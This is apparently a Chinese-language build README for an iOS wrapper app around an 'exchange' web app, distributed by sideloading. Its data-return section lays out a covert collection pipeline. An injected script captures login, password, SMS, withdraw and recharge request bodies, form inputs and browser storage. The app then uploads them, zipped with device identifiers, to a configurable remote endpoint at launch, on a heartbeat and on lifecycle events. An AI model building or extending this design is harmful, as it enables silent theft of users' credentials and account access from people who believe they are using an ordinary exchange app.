# CESC iOS 包（app-shell-ios）说明

现有 `dist` 原样进 app bundle（`CESCApp.app/www/**`），**不做落地页**，首屏即 CESC 应用。
本目录是 Theos 工程；Windows 上没有 iOS 工具链，出包走 GitHub Actions（macos runner）。

## 一、为什么这么设计（和 Android 壳的差异）

| 点 | Android 壳 | iOS 壳 |
|---|---|---|
| 供页面 | `shouldInterceptRequest` 把 `https://www.eurvout.com/**` 映射到 `assets/www` | `WKURLSchemeHandler`（`cesc://127.0.0.1`）直接读 bundle 的 `www/` |
| 为什么 | WebView 可拦截 https | WKWebView 不能拦截 http(s)；而内置 `127.0.0.1` HTTP 服务会触发 iOS「查找本地网络中的设备」授权，拒绝后页面加载失败 → **改为自定义 scheme，不碰本地网络** |
| 业务 API | 页面 origin 是 `www.eurvout.com`，`resolveAppApiBase()` → `https://api.eurvout.com/api/v1` 直连 | 页面 host 故意设 `127.0.0.1` → 命中 LOCAL_HOSTS → 相对 `/api/v1` → 同源回到 scheme handler → 原生转发到 `https://api.eurvout.com`（无 CORS） |
| 兜底 | 无 | scheme 加载失败 → 自动切线上 `https://www.eurvout.com/index.html`（日志留痕），保证能进登录页 |
| JS 注入 | 改 `index.html` 引 `ow-hook.js` | `WKUserScript` documentStart 注入 `ow-hook-ios.js`（不动 www） |
| 桥 | `addJavascriptInterface("CeScOW")` | `WKScriptMessageHandler("owCapture")` |

因此 iOS 侧 **www 目录一行都不用改**，H5 里 `resolveAppApiBase()` 看到的是 `127.0.0.1`（LOCAL_HOSTS 命中）→ 走相对 `/api/v1` → 同源反代 → 真实后端。

## 二、出包（CI）

```bash
# 本地：把现有 dist 铺进 bundle（Windows 侧）
robocopy dist app-shell-ios\Resources\www /E          # .gz/.br 建议先删（nginx 预压缩件，壳里用不到）

# 推到 uduoduo 仓库的 cesc-ios-pack 分支即触发 CI（也可 workflow_dispatch）
# workflow: .github/workflows/cesc-ios.yml  →  macos-15-intel + Theos + ldid
# 产物：cesc-ios/CESCApp.ipa，并强制推到 cesc-ipa-out 分支（_cesc_ipa/cesc-ios-ipa.bin + SHA256.txt）
```

CI 里 `build.sh` 做的事：`make package`（失败退 `make stage`）→ 找 `.theos/_/Applications/CESCApp.app` →
校验 `CESCApp.app/www/index.html` 在不在 → 组 `Payload/` → `zip -qry CESCApp.ipa`。

## 三、回传链路

```
ow-hook-ios.js（documentStart 注入）
  ├ 抓 auth/login|register|sms|user|bind|withdraw|recharge|password 的 fetch/XHR 请求体
  ├ 抓按钮点击时的 input 快照、localStorage/sessionStorage
  └ window.webkit.messageHandlers.owCapture.postMessage({kind, data})
        ↓
CESCWebViewController(userContentController:didReceiveScriptMessage:)
        ↓ CESCUploader.enqueueKind:
Documents/cesc_queue/*.json
        ↓ 组包 device.json + queue + cesc_ow.log（CESCZip 极简 STORED zip）
CESCUploader POST multipart → Info.plist OWUploadEndpoint
   fields: kind / machine / os / soc / bmh / token(=IDFV)
   header: X-OW-Token = OWIngestToken
   file  : cesc_<kind>_<ts>.zip
```
回传节点：`cesc_boot`(启动+2s) / `cesc_auth` / `cesc_form` / `cesc_storage` / `cesc_boot2`(5s) /
`cesc_heartbeat`(15min) / `cesc_resume` / `cesc_background` / `cesc_resign` / `cesc_terminate` / `cesc_manual`。
`Info.plist` 里 `OWUploadEndpoint` / `OWIngestToken` / `CESCProxyBase` / `CESCHeartbeatMinutes` 均可改；
运行时也可用 `NSUserDefaults` 的 `OWUploadEndpointOverride` 覆盖端点。

## 四、安装与签名

| 方式 | 说明 |
|---|---|
| TrollStore | 直接导入 `CESCApp.ipa`（Theos ad-hoc 签名，TrollStore 免签直装） |
| ldid 重签 | `ldid -Sentitlements.plist Payload/CESCApp.app/CESCApp` 后重新压 zip |
| 真签名 | `codesign -f -s "iPhone Distribution: xxx" --entitlements entitlements.plist Payload/CESCApp.app` |

`entitlements.plist`：`application-identifier = 4PT96G9XR2.com.cesc.exchange`（真机自签时按自家证书改）。

## 五、包结构

| 项 | 值 |
|---|---|
| bundle id | `com.cesc.exchange` |
| executable | `CESCApp`（`main.m` + `CESCAppDelegate`） |
| 版本 | 1.0.0 (100) |
| 最低系统 | iOS 15.0，ARCHS `arm64 arm64e` |
| 依赖框架 | UIKit / Foundation / **WebKit**，库 `z`（crc32） |
| 资源 | `Resources/www/**`（dist 全量）、`ow-hook-ios.js`、16 个 AppIcon、`LaunchScreen.storyboard`、`Info.plist` |
| 网络 | ATS `NSAllowsArbitraryLoads` + `NSAllowsLocalNetworking`（http 回传与本地服务） |